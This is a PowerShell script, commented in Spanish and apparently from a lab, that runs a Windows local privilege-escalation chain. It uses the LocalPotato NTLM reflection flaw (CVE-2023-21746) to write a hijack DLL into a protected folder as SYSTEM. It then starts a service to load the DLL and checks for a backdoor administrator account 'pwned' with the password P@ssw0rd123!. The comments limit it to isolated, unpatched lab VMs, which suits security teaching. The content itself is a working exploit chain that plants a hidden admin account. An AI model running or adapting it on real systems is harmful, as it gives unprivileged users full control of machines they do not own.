<#
  run-localpotato.ps1   (ejecutar como usuario SIN privilegios)
  Orquesta la cadena LocalPotato + DLL Hijacking.

  Bloques que deben estar en esta carpeta:
    - LocalPotato.exe   (binario OFICIAL de los autores; este lab no lo incluye)
    - hijackme.dll      (compilada desde payload.c)

  La gracia: el usuario NO puede escribir en C:\PrivSvc (ACL). LocalPotato escribe
  la DLL ahi *como SYSTEM* via reflexion NTLM; luego disparamos el servicio.
  Solo para VM de laboratorio AISLADA y sin el parche de CVE-2023-21746.
#>
$ErrorActionPreference = 'Stop'
$here   = Split-Path -Parent $MyInvocation.MyCommand.Path
$lp     = Join-Path $here 'LocalPotato.exe'
$dll    = Join-Path $here 'hijackme.dll'
$target = 'C:\PrivSvc\hijackme.dll'           # destino protegido (solo Admin/SYSTEM)

foreach ($f in @($lp,$dll)) {
    if (-not (Test-Path $f)) { throw "Falta $f (ver README: LocalPotato.exe oficial + compilar hijackme.dll)" }
}

Write-Host "[*] Soy: $(whoami)"
Write-Host "[*] Comprobando que NO puedo escribir directamente en C:\PrivSvc ..."
try {
    Set-Content -Path $target -Value 'test' -ErrorAction Stop
    Write-Warning "He podido escribir directamente: la ACL no esta restringida (revisa setup)."
    Remove-Item $target -ErrorAction SilentlyContinue
} catch {
    Write-Host "[+] Correcto: acceso denegado como usuario normal (por eso usamos LocalPotato)."
}

# LocalPotato escribe el fichero como SYSTEM en C$ (ruta relativa a C:\).
# Sintaxis del binario oficial:  LocalPotato.exe -i <origen> -o <destino_relativo_a_C$>
Write-Host "[*] Escribiendo la DLL en C:\PrivSvc como SYSTEM via LocalPotato ..."
& $lp -i $dll -o 'PrivSvc\hijackme.dll'

if (Test-Path $target) { Write-Host "[+] DLL escrita en $target (como SYSTEM)." }
else { throw "LocalPotato no escribio el fichero (¿VM parcheada? ¿sintaxis del binario?)." }

Write-Host "[*] Disparando el servicio SYSTEM para que cargue la DLL ..."
sc.exe start PrivSvc | Out-Null     # dara error 1053 (no es un servicio real) pero carga la DLL
Start-Sleep -Seconds 2

Write-Host "[*] Comprobando resultado ..."
$admins = (net localgroup Administradores 2>$null) + (net localgroup Administrators 2>$null)
if ($admins | Select-String -Quiet 'pwned') {
    Write-Host "[+] EXITO: usuario 'pwned' (P@ssw0rd123!) en el grupo de administradores." -ForegroundColor Green
} else {
    Write-Host "[-] No se observa 'pwned'. Revisa el payload / arranque del servicio." -ForegroundColor Yellow
}
